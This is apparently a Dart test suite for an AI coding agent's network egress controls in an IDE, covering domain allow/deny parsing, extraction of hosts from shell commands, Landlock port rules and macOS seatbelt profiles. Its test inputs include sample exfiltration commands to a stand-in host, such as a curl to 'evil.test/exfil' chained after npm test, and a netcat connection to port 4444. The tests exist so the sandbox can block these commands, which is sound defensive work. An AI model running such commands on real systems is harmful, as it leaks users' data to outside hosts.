import 'dart:io';

import 'package:flutter_test/flutter_test.dart';
import 'package:my_ide/ai/agent_runner.dart' show AgentMode;
import 'package:my_ide/ai/approval_gate.dart';
import 'package:my_ide/ai/provider_config.dart';
import 'package:my_ide/ai/tool_registry.dart';
import 'package:my_ide/fs/landlock_sandbox.dart';
import 'package:my_ide/fs/workspace_fs.dart';
import 'package:my_ide/settings/settings_store.dart';
import 'package:shared_preferences/shared_preferences.dart';

/// H3 回归：命令级网络出口策略（allow/deny 域名列表，deny 优先；默认空=
/// 不限制保持现状）。
///
/// 校验口径（任务清单 H3）：
/// - 通用预检层：条目解析/匹配（deny 优先、allow 白名单、通配、端口）、
///   常见命令形态的 URL/host 提取（curl/wget/git/ssh/nc 等 + 旗标值不
///   误报）、未配置零回归、run_command 全链路预检先于审批。
/// - Linux 加固层（假 libc，绝不真调 syscall）：allow 白名单 → NET_PORT
///   connect 端口规则（80/443 + 显式端口）；ABI<4/绑定层未实现 fail-closed。
/// - macOS 加固层：seatbelt profile 网络段按 allow/deny 生成（纯文本断言；
///   真实 sandbox-exec 集成标注 skip，需本机网络）。

AiProviderConfig _provider() => AiProviderConfig(
  id: 't',
  name: 't',
  baseUrl: 'http://127.0.0.1',
  fullUrl: true,
);

List<String> _hostsOf(String command) =>
    extractEgressHosts(command).map((e) => e.toString()).toList();

void _mockEgressPrefs({String allow = '', String deny = ''}) {
  SharedPreferences.setMockInitialValues({
    if (allow.isNotEmpty) CommandPolicy.egressAllowPrefKey: allow,
    if (deny.isNotEmpty) CommandPolicy.egressDenyPrefKey: deny,
  });
  CommandPolicy.invalidateEgressPolicyCache();
}

// ---------------------------------------------------------------------------
// Landlock 假 libc（H3-b）：完整实现含 NET_PORT 能力；另有仅实现
// LandlockSyscalls 的旧面假实现（验证 fail-closed）。
// ---------------------------------------------------------------------------

class _FakeEgressSyscalls implements LandlockSyscalls, LandlockNetPortSyscalls {
  _FakeEgressSyscalls({this.abi = 4});
  int abi;
  final List<String> calls = <String>[];
  int netPortRuleReturn = 0;
  void Function(String wrapper)? onPrepareShellExec;

  @override
  LandlockProbe probe() {
    calls.add('probe');
    return LandlockProbe.supported(abi);
  }

  @override
  int createRuleset(int fs, int net) {
    calls.add('createRuleset fs=$fs net=$net');
    return 7;
  }

  @override
  int addPathBeneath(int fd, int parent, int rights) {
    calls.add('addPathBeneath $parent $rights');
    return 0;
  }

  @override
  int addNetPortRule(int fd, int port, int rights) {
    calls.add('addNetPortRule $port $rights');
    return netPortRuleReturn;
  }

  @override
  int restrictSelf(int fd) {
    calls.add('restrictSelf');
    return 0;
  }

  @override
  int prctlNoNewPrivs() {
    calls.add('prctlNoNewPrivs');
    return 0;
  }

  @override
  int openPathOpath(String path) {
    calls.add('openPathOpath $path');
    return 8;
  }

  @override
  void closeFd(int fd) => calls.add('closeFd $fd');

  @override
  int lastErrno() => 0;

  @override
  int fork() {
    calls.add('fork');
    return 424242;
  }

  @override
  int setsid() {
    calls.add('setsid');
    return 0;
  }

  @override
  LandlockShellExec? prepareShellExec(String w) {
    calls.add('prepareShellExec');
    onPrepareShellExec?.call(w);
    return LandlockShellExec(
      executablePath: '/bin/sh',
      argv: const ['/bin/sh', '-c'],
      wrapperForTest: w,
    );
  }

  @override
  int execvePrepared(LandlockShellExec p) {
    calls.add('execvePrepared');
    return 0;
  }

  @override
  void exitProcess(int code) => calls.add('exitProcess $code');

  @override
  int waitpidNoHang(int pid) => -1; // ECHILD：父侧走状态文件兜底

  @override
  int killGroup(int pid) => 0;

  @override
  void releaseShellExec(LandlockShellExec prep) {}
}

/// 旧面假实现：未实现 LandlockNetPortSyscalls（模拟既有注入面）。
class _FakeLegacySyscalls implements LandlockSyscalls {
  _FakeLegacySyscalls({this.abi = 4});
  int abi;
  final List<String> calls = <String>[];

  @override
  LandlockProbe probe() => LandlockProbe.supported(abi);

  @override
  int createRuleset(int fs, int net) {
    calls.add('createRuleset');
    return 7;
  }

  @override
  int addPathBeneath(int fd, int parent, int rights) => 0;

  @override
  int restrictSelf(int fd) => 0;

  @override
  int prctlNoNewPrivs() => 0;

  @override
  int openPathOpath(String path) => 8;

  @override
  void closeFd(int fd) => calls.add('closeFd $fd');

  @override
  int lastErrno() => 0;

  @override
  int fork() {
    calls.add('fork');
    return 424242;
  }

  @override
  int setsid() => 0;

  @override
  LandlockShellExec? prepareShellExec(String w) => LandlockShellExec(
    executablePath: '/bin/sh',
    argv: const ['/bin/sh', '-c'],
    wrapperForTest: w,
  );

  @override
  int execvePrepared(LandlockShellExec p) => 0;

  @override
  void exitProcess(int code) {}

  @override
  int waitpidNoHang(int pid) => -1;

  @override
  int killGroup(int pid) => 0;

  @override
  void releaseShellExec(LandlockShellExec prep) {}
}

/// 假 libc happy-path 钩子：解析包装脚本路径并落 status/out（与
/// landlock_sandbox_test 同契约）。
void _fakeCompleteViaStatusFiles(
  _FakeEgressSyscalls fake, {
  String out = 'hello\n',
}) {
  fake.onPrepareShellExec = (wrapper) {
    final reOut = RegExp(r"\} > '([^']*)' 2> '([^']*)'");
    final reStatus = RegExp(r"echo \$\? > '([^']*)'");
    final mOut = reOut.firstMatch(wrapper);
    final mStatus = reStatus.firstMatch(wrapper);
    if (mOut == null || mStatus == null) return;
    File(mOut.group(1)!).writeAsStringSync(out);
    File(mStatus.group(1)!).writeAsStringSync('0\n');
  };
}

void main() {
  setUp(() {
    // 出口策略为进程级 60s 缓存：每用例复位，防跨用例污染。
    CommandPolicy.invalidateEgressPolicyCache();
  });

  tearDown(() {
    ToolRegistry.landlockPlatformSupportedForTest = null;
    ToolRegistry.landlockSyscallsForTest = null;
  });

  group('H3 条目解析（EgressPolicy.parse）', () {
    test('URL/路径/user@ 粘贴剥离、大小写归一、通配与端口', () {
      final p = EgressPolicy.parse(
        'https://Good.Test/path, *.a.test, sub.b.test:8443',
        'EVIL.test',
      );
      expect(p.configured, isTrue);
      expect(CommandPolicy.checkEgress('curl https://good.test', p).blocked, isFalse);
      expect(CommandPolicy.checkEgress('curl https://x.a.test', p).blocked, isFalse);
      expect(CommandPolicy.checkEgress('curl https://a.test', p).blocked, isFalse);
      expect(
        CommandPolicy.checkEgress('curl https://sub.b.test:8443', p).blocked,
        isFalse,
      );
      expect(CommandPolicy.checkEgress('curl https://evil.test', p).blocked, isTrue);
      expect(
        CommandPolicy.checkEgress('curl https://other.test', p).blocked,
        isTrue,
        reason: 'allow 非空时未列条目拒绝',
      );
    });

    test(r'非法条目丢弃：IPv6 裸地址、含 $/通配中缀、空段', () {
      final p = EgressPolicy.parse(':::, foo\$bar, a.*.b, , ,', 'ok.test');
      expect(p.allow, isEmpty);
      expect(p.deny.length, 1);
    });

    test('通配语义：*.base 匹配 base 自身与子域，不匹配拼后缀', () {
      final p = EgressPolicy.parse('', '*.good.test');
      expect(p.denyMatches(const EgressHostRef('good.test', null)), isTrue);
      expect(p.denyMatches(const EgressHostRef('x.good.test', null)), isTrue);
      expect(
        p.denyMatches(const EgressHostRef('evil.good.test.evil.io', null)),
        isFalse,
      );
    });

    test('端口条目匹配：显式端口相等命中、目标端口未知按主机命中', () {
      final p = EgressPolicy.parse('db.test:5432', '');
      expect(p.allowMatches(const EgressHostRef('db.test', 5432)), isTrue);
      expect(p.allowMatches(const EgressHostRef('db.test', 3306)), isFalse);
      expect(p.allowMatches(const EgressHostRef('db.test', null)), isTrue);
      final any = EgressPolicy.parse('db.test', '');
      expect(any.allowMatches(const EgressHostRef('db.test', 3306)), isTrue);
    });

    test('两表均空 = 未配置（保持现状）', () {
      expect(EgressPolicy.parse('', '').configured, isFalse);
      expect(EgressPolicy.unconfigured.configured, isFalse);
    });
  });

  group('H3 端口展开（landlock/seatbelt 原料）', () {
    test('landlockAllowPorts：host-only 展开 80/443，deny 不收缩，allow 空不放宽', () {
      expect(
        EgressPolicy.parse('a.test, b.test:8080', '').landlockAllowPorts(),
        {80, 443, 8080},
      );
      expect(EgressPolicy.parse('', 'x.test:8080').landlockAllowPorts(), isEmpty);
      // deny 条目不剔除端口：allow 无端口条目已授予任意端口，剔除会反向
      // 打断合法主机（主机级 deny 由预检层承担，端口粒度局限）。
      expect(
        EgressPolicy.parse('a.test', 'b.test:443').landlockAllowPorts(),
        {80, 443},
      );
    });

    test('seatbeltAllowRefs/DenyRefs：host-only 展开双端口，通配条目跳过', () {
      final allow = EgressPolicy.parse('api.t.test, w.t.test:8080, *.x.test', '');
      expect(allow.seatbeltAllowRefs().map((e) => e.toString()).toList(), [
        'api.t.test:80',
        'api.t.test:443',
        'w.t.test:8080',
      ]);
      final deny = EgressPolicy.parse('', 'bad.t.test:443, *.wild.test');
      expect(deny.seatbeltDenyRefs().map((e) => e.toString()).toList(), [
        'bad.t.test:443',
      ]);
    });
  });

  group('H3 通用预检（checkEgress）', () {
    test('deny 优先：目标同时在 allow 与 deny → 拒绝且理由指 deny', () {
      final p = EgressPolicy.parse('evil.test, good.test', 'evil.test');
      final v = CommandPolicy.checkEgress('curl https://evil.test', p);
      expect(v.blocked, isTrue);
      expect(v.reason, contains('deny'));
    });

    test('多目标命令任一命中即拒（deny 命中压过其余 allow 命中）', () {
      final p = EgressPolicy.parse('good.test', 'bad.test');
      expect(
        CommandPolicy.checkEgress(
          'curl https://good.test https://bad.test',
          p,
        ).blocked,
        isTrue,
      );
    });

    test('allow 白名单：列内放行、未列拒绝；deny-only 未命中放行', () {
      final allow = EgressPolicy.parse('good.test', '');
      expect(CommandPolicy.checkEgress('curl https://good.test/a', allow).blocked, isFalse);
      expect(CommandPolicy.checkEgress('curl https://bad.test', allow).blocked, isTrue);
      final denyOnly = EgressPolicy.parse('', 'evil.test');
      expect(
        CommandPolicy.checkEgress('curl https://other.test', denyOnly).blocked,
        isFalse,
      );
      expect(
        CommandPolicy.checkEgress('curl https://evil.test', denyOnly).blocked,
        isTrue,
      );
    });

    test('未配置零回归：任何命令放行（含网络命令）', () {
      final p = EgressPolicy.parse('', '');
      expect(CommandPolicy.checkEgress('curl https://any.test', p).blocked, isFalse);
      expect(
        CommandPolicy.checkEgress('curl https://any.test', EgressPolicy.unconfigured)
            .blocked,
        isFalse,
      );
    });

    test('无静态网络目标的命令不受 allow 白名单影响', () {
      final p = EgressPolicy.parse('good.test', '');
      expect(CommandPolicy.checkEgress('ls -la && npm test', p).blocked, isFalse);
      expect(CommandPolicy.checkEgress('git status', p).blocked, isFalse);
    });

    test('常见命令形态下 deny 命中（git/ssh/nc 同样拦截）', () {
      final p = EgressPolicy.parse('', 'evil.test');
      expect(
        CommandPolicy.checkEgress('git clone https://evil.test/u/r.git', p).blocked,
        isTrue,
      );
      expect(CommandPolicy.checkEgress('ssh evil.test', p).blocked, isTrue);
      expect(CommandPolicy.checkEgress('nc evil.test 4444', p).blocked, isTrue);
      expect(
        CommandPolicy.checkEgress('npm test && curl https://evil.test/exfil', p)
            .blocked,
        isTrue,
        reason: '链式藏段同样命中',
      );
    });
  });

  group('H3 网络目标提取（extractEgressHosts）', () {
    test('curl/wget：URL、裸域名、显式端口、scheme 默认端口', () {
      expect(_hostsOf('curl https://api.good.test/repos'), contains('api.good.test:443'));
      expect(_hostsOf('curl http://evil.test:8080/x'), contains('evil.test:8080'));
      expect(_hostsOf('curl evil.test/file.tgz'), contains('evil.test'));
      expect(_hostsOf('wget -q https://a.test/x.tar.gz'), contains('a.test:443'));
      expect(_hostsOf('wget ftp://files.test/pub/f'), contains('files.test:21'));
    });

    test('curl 旗标值不误报：-o 输出文件、-H 头、-d 数据、-m 数值', () {
      final hs = _hostsOf(
        r'''curl -o out.json -H "X-A: b" -d '{"k":1}' -m 10 https://good.test/x''',
      );
      expect(hs, ['good.test:443'], reason: '旗标值均不产生目标：$hs');
    });

    test('curl --resolve 值首段为目标 host', () {
      expect(
        _hostsOf('curl --resolve evil.test:443:1.2.3.4 https://good.test'),
        contains('evil.test'),
      );
    });

    test('git：https/scp/裸 host:path；远端别名与本地子命令零误报', () {
      expect(_hostsOf('git clone https://github.com/u/r.git'), contains('github.com:443'));
      expect(_hostsOf('git push git@github.com:u/r.git main'), contains('github.com'));
      expect(_hostsOf('git clone github.com:user/repo.git'), contains('github.com'));
      expect(_hostsOf('git fetch origin'), isEmpty);
      expect(_hostsOf('git status'), isEmpty);
    });

    test('ssh/scp/rsync/nc/telnet/ping/dig', () {
      expect(_hostsOf('ssh deploy@web1.test'), contains('web1.test'));
      expect(_hostsOf('ssh -p 2222 backup.test'), contains('backup.test'));
      expect(_hostsOf('scp -P 2222 f.txt host.test:/tmp/'), contains('host.test'));
      expect(_hostsOf('rsync -av src/ mirror.test::mod'), contains('mirror.test'));
      expect(_hostsOf('nc -z db.test 5432'), contains('db.test:5432'));
      expect(_hostsOf('telnet evil.test 23'), contains('evil.test:23'));
      expect(_hostsOf('ping -c 3 evil.test'), contains('evil.test'));
      expect(_hostsOf('dig @8.8.8.8 evil.test'), containsAll(['8.8.8.8', 'evil.test']));
    });

    test('链式/环境前缀藏段；无网络命令零误报', () {
      expect(_hostsOf('npm test && curl https://evil.test/exfil'), contains('evil.test:443'));
      expect(_hostsOf('echo ok; wget http://x.test'), contains('x.test:80'));
      expect(_hostsOf('ls -la'), isEmpty);
      expect(_hostsOf('flutter analyze'), isEmpty);
      expect(_hostsOf('git status && npm test'), isEmpty);
    });

    test('IPv6 括号形态与 localhost', () {
      expect(_hostsOf("curl 'http://[::1]:8080/'"), contains('::1:8080'));
      expect(_hostsOf('curl http://localhost:3000/api'), contains('localhost:3000'));
    });
  });

  group('H3-b landlock 端口规则（假 libc，绝不真调 syscall）', () {
    test('build：egress allow → netPortRules 按 80/443/显式端口排序且仅 connectTcp', () {
      final spec = LandlockProfile.build(
        tier: LandlockTier.workspaceWrite,
        workspaceRoot: '/tmp/h3-ws',
        abi: 4,
        egress: EgressPolicy.parse('b.test:8080, a.test', ''),
      );
      expect(spec.netPortRules.map((r) => r.port), [80, 443, 8080]);
      for (final r in spec.netPortRules) {
        expect(r.allowedRights, LandlockNetAccess.connectTcp, reason: 'bind 维持全禁');
      }
    });

    test('build：未配置与 deny-only → netPortRules 空（保持全禁，不放宽）', () {
      for (final e in [null, EgressPolicy.parse('', 'x.test:8080')]) {
        final spec = LandlockProfile.build(
          tier: LandlockTier.workspaceWrite,
          workspaceRoot: '/tmp/h3-ws',
          abi: 4,
          egress: e,
        );
        expect(spec.netPortRules, isEmpty);
      }
    });

    test('run：NET_PORT 规则在 path 规则后、fork 前逐条下发', () async {
      final fake = _FakeEgressSyscalls(abi: 4);
      _fakeCompleteViaStatusFiles(fake);
      final r = await LandlockSandbox.run(
        command: 'curl https://b.test:8080',
        workspaceRoot: '/tmp/h3-ws',
        syscalls: fake,
        timeoutSec: 5,
        egress: EgressPolicy.parse('b.test:8080', ''),
      );
      expect(r.refused, isNull, reason: 'happy path 不得拒绝：${r.refused}');
      expect(r.exitCode, 0);
      expect(
        fake.calls.where((c) => c.startsWith('addNetPortRule')).toList(),
        ['addNetPortRule 8080 ${LandlockNetAccess.connectTcp}'],
      );
      final netIdx = fake.calls.indexWhere((c) => c.startsWith('addNetPortRule'));
      final pathIdx = fake.calls.lastIndexWhere((c) => c.startsWith('addPathBeneath'));
      final forkIdx = fake.calls.indexOf('fork');
      expect(netIdx, greaterThan(pathIdx));
      expect(netIdx, lessThan(forkIdx));
    });

    test('run：绑定层未实现 NET_PORT（旧注入面）→ fail-closed 拒绝，不 fork', () async {
      final fake = _FakeLegacySyscalls(abi: 4);
      final r = await LandlockSandbox.run(
        command: 'curl https://a.test',
        workspaceRoot: '/tmp/h3-ws',
        syscalls: fake,
        timeoutSec: 5,
        egress: EgressPolicy.parse('a.test', ''),
      );
      expect(r.refused, contains('未实现 NET_PORT'));
      expect(fake.calls.any((c) => c.startsWith('fork')), isFalse);
    });

    test('run：ABI<4 无 NET_PORT 能力 → 拒绝（不放宽不裸跑）', () async {
      final fake = _FakeEgressSyscalls(abi: 1);
      final r = await LandlockSandbox.run(
        command: 'curl https://a.test',
        workspaceRoot: '/tmp/h3-ws',
        syscalls: fake,
        timeoutSec: 5,
        egress: EgressPolicy.parse('a.test', ''),
      );
      expect(r.refused, contains('ABI<4'));
      expect(fake.calls.any((c) => c.startsWith('fork')), isFalse);
    });

    test('run：addNetPortRule 失败 → 拒绝且 ruleset fd 关闭', () async {
      final fake = _FakeEgressSyscalls(abi: 4)..netPortRuleReturn = -1;
      final r = await LandlockSandbox.run(
        command: 'curl https://b.test:8080',
        workspaceRoot: '/tmp/h3-ws',
        syscalls: fake,
        timeoutSec: 5,
        egress: EgressPolicy.parse('b.test:8080', ''),
      );
      expect(r.refused, contains('landlock_add_rule(NET_PORT 8080)'));
      expect(fake.calls.contains('closeFd 7'), isTrue, reason: 'ruleset fd 关闭');
      expect(fake.calls.any((c) => c.startsWith('fork')), isFalse);
    });

    test('审计文本含 allow net-port 与端口粒度局限声明', () {
      final spec = LandlockProfile.build(
        tier: LandlockTier.workspaceWrite,
        workspaceRoot: '/tmp/h3-ws',
        abi: 4,
        egress: EgressPolicy.parse('a.test', ''),
      );
      final text = spec.auditText;
      expect(text, contains('allow net-port:'));
      expect(text, contains('80(connect_tcp)'));
      expect(text, contains('443(connect_tcp)'));
      expect(text, contains('无 host/IP 粒度'));
    });
  });

  group('H3-c seatbelt profile 网络段', () {
    test('未配置：保持 (deny network*)（回归零变化）', () {
      expect(
        ToolRegistry.seatbeltProfileFor('/tmp/h3-ws'),
        contains('(deny network*)'),
      );
      expect(
        ToolRegistry.seatbeltProfileFor(
          '/tmp/h3-ws',
          egress: EgressPolicy.unconfigured,
        ),
        contains('(deny network*)'),
      );
    });

    test('allow 白名单：逐主机端口 allow + mDNS 套接字，且移除全禁 deny', () {
      final p = ToolRegistry.seatbeltProfileFor(
        '/tmp/h3-ws',
        egress: EgressPolicy.parse('api.good.test, web.test:8080', ''),
      );
      expect(p, contains('(allow network-outbound (remote ip "api.good.test:80"))'));
      expect(p, contains('(allow network-outbound (remote ip "api.good.test:443"))'));
      expect(p, contains('(allow network-outbound (remote ip "web.test:8080"))'));
      expect(p, contains('/var/run/mDNSResponder'));
      expect(p, contains('(deny default)'), reason: '其余网络由 deny default 兜底');
      expect(p, isNot(contains('(deny network*)')));
    });

    test('deny-only：deny 子句先于宽放行（两种引擎语义下均正确）', () {
      final p = ToolRegistry.seatbeltProfileFor(
        '/tmp/h3-ws',
        egress: EgressPolicy.parse('', 'bad.test:443'),
      );
      final denyIdx = p.indexOf('(deny network-outbound (remote ip "bad.test:443"))');
      final allowIdx = p.indexOf('(allow network-outbound (remote ip))');
      expect(denyIdx, greaterThanOrEqualTo(0));
      expect(allowIdx, greaterThan(denyIdx));
    });

    test('通配条目跳过（无法表达为 remote ip 过滤器，预检层仍生效）', () {
      final p = ToolRegistry.seatbeltProfileFor(
        '/tmp/h3-ws',
        egress: EgressPolicy.parse('*.wild.test', ''),
      );
      expect(p, isNot(contains('wild.test:')));
    });
  });

  group('H3 集成：run_command 预检（ToolRegistry 全链路）', () {
    test('deny 命中：先于审批直接拒绝，审批不弹出', () async {
      _mockEgressPrefs(deny: 'evil.test');
      final dir = await Directory.systemTemp.createTemp('h3-deny-');
      addTearDown(() async {
        if (await dir.exists()) await dir.delete(recursive: true);
      });
      final gate = ApprovalGate();
      final reg = ToolRegistry(gate: gate);
      final r = await reg.executeWithGuards(
        toolName: 'run_command',
        args: {'command': 'curl http://evil.test/x'},
        mode: AgentMode.agent,
        provider: _provider(),
        model: AiModelOption(id: 'm'),
        rootPath: dir.path,
        sessionId: 'h3-deny',
      );
      expect(r?.ok, isFalse);
      expect(r?.output, contains('deny'));
      expect(gate.pendingApproval, isNull, reason: '预检拒绝不得进审批');
      await reg.dispose();
    });

    test('allow 白名单：未列域名拒绝；列内命令走既有审批并正常执行', () async {
      _mockEgressPrefs(allow: 'good.test');
      final dir = await Directory.systemTemp.createTemp('h3-allow-');
      addTearDown(() async {
        if (await dir.exists()) await dir.delete(recursive: true);
      });
      final gate = ApprovalGate();
      final reg = ToolRegistry(gate: gate);
      final r1 = await reg.executeWithGuards(
        toolName: 'run_command',
        args: {'command': 'curl http://bad.test/x'},
        mode: AgentMode.agent,
        provider: _provider(),
        model: AiModelOption(id: 'm'),
        rootPath: dir.path,
        sessionId: 'h3-allow',
      );
      expect(r1?.ok, isFalse);
      expect(r1?.output, contains('allow'));
      expect(gate.pendingApproval, isNull);
      // 列内目标（echo 参数中的 URL）不受影响：走 first-seen 审批后执行。
      final pending = reg.executeWithGuards(
        toolName: 'run_command',
        args: {'command': 'echo https://good.test/ok'},
        mode: AgentMode.agent,
        provider: _provider(),
        model: AiModelOption(id: 'm'),
        rootPath: dir.path,
        sessionId: 'h3-allow',
      );
      for (var i = 0; i < 500 && gate.pendingApproval == null; i++) {
        await Future<void>.delayed(const Duration(milliseconds: 10));
      }
      expect(gate.pendingApproval, isNotNull, reason: '审批未在 5s 内弹出');
      gate.resolveApproval(true);
      final r2 = await pending;
      expect(r2?.ok, isTrue, reason: 'allow 命中不应被预检拦截：${r2?.output}');
      expect(r2?.output, contains('https://good.test/ok'));
      await reg.dispose();
    });

    test('未配置零回归：网络命令仍走既有审批流（不新增拒绝）', () async {
      _mockEgressPrefs();
      final dir = await Directory.systemTemp.createTemp('h3-regress-');
      addTearDown(() async {
        if (await dir.exists()) await dir.delete(recursive: true);
      });
      final gate = ApprovalGate();
      final reg = ToolRegistry(gate: gate);
      final pending = reg.executeWithGuards(
        toolName: 'run_command',
        args: {'command': 'curl http://any.test/x'},
        mode: AgentMode.agent,
        provider: _provider(),
        model: AiModelOption(id: 'm'),
        rootPath: dir.path,
        sessionId: 'h3-regress',
      );
      for (var i = 0; i < 500 && gate.pendingApproval == null; i++) {
        await Future<void>.delayed(const Duration(milliseconds: 10));
      }
      expect(gate.pendingApproval, isNotNull, reason: '既有审批流不变');
      gate.resolveApproval(false);
      expect(await pending, isNull);
      await reg.dispose();
    });
  });

  group('H3 设置项（SettingsStore egress 配置）', () {
    test('allow/deny 读写 + 写侧缓存失效 + 预检联动', () async {
      SharedPreferences.setMockInitialValues({});
      final store = await SettingsStore.init();
      expect(store.agentEgressAllow, '');
      expect(store.agentEgressDeny, '');
      expect((await CommandPolicy.egressPolicyCached()).configured, isFalse);
      await store.setAgentEgressAllow('good.test');
      await store.setAgentEgressDeny('evil.test');
      expect(store.agentEgressAllow, 'good.test');
      expect(store.agentEgressDeny, 'evil.test');
      // 写侧失效：60s 缓存内立即可见。
      final policy = await CommandPolicy.egressPolicyCached();
      expect(policy.configured, isTrue);
      expect(CommandPolicy.checkEgress('curl https://evil.test', policy).blocked, isTrue);
      expect(CommandPolicy.checkEgress('curl https://good.test', policy).blocked, isFalse);
    });
  });

  group('H3 真实平台集成（标注 skip，需本机网络与沙箱能力）', () {
    test('macOS seatbelt：allow 域名经 sandbox-exec curl 成功', skip: '需真实网络与 '
        'macOS sandbox-exec 手动验证（本机 mac 可跑）：配置 allow=github.com 后 '
        'sandbox-exec -f <profile> curl -sI https://github.com 应成功，'
        'curl https://example.com 应被拒', () async {
      final profile = ToolRegistry.seatbeltProfileFor(
        Directory.systemTemp.path,
        egress: EgressPolicy.parse('github.com', ''),
      );
      final f = File(
        '${Directory.systemTemp.path}/h3-manual-${DateTime.now().microsecondsSinceEpoch}.sb',
      );
      await f.writeAsString(profile);
      addTearDown(() async {
        if (await f.exists()) await f.delete();
      });
      final ok = await Process.run('sandbox-exec', [
        '-f', f.path, '/bin/sh', '-c', 'curl -sI https://github.com',
      ]);
      expect(ok.exitCode, 0);
      final blocked = await Process.run('sandbox-exec', [
        '-f', f.path, '/bin/sh', '-c', 'curl -sI https://example.com',
      ]);
      expect(blocked.exitCode, isNot(0));
    });
  });
}
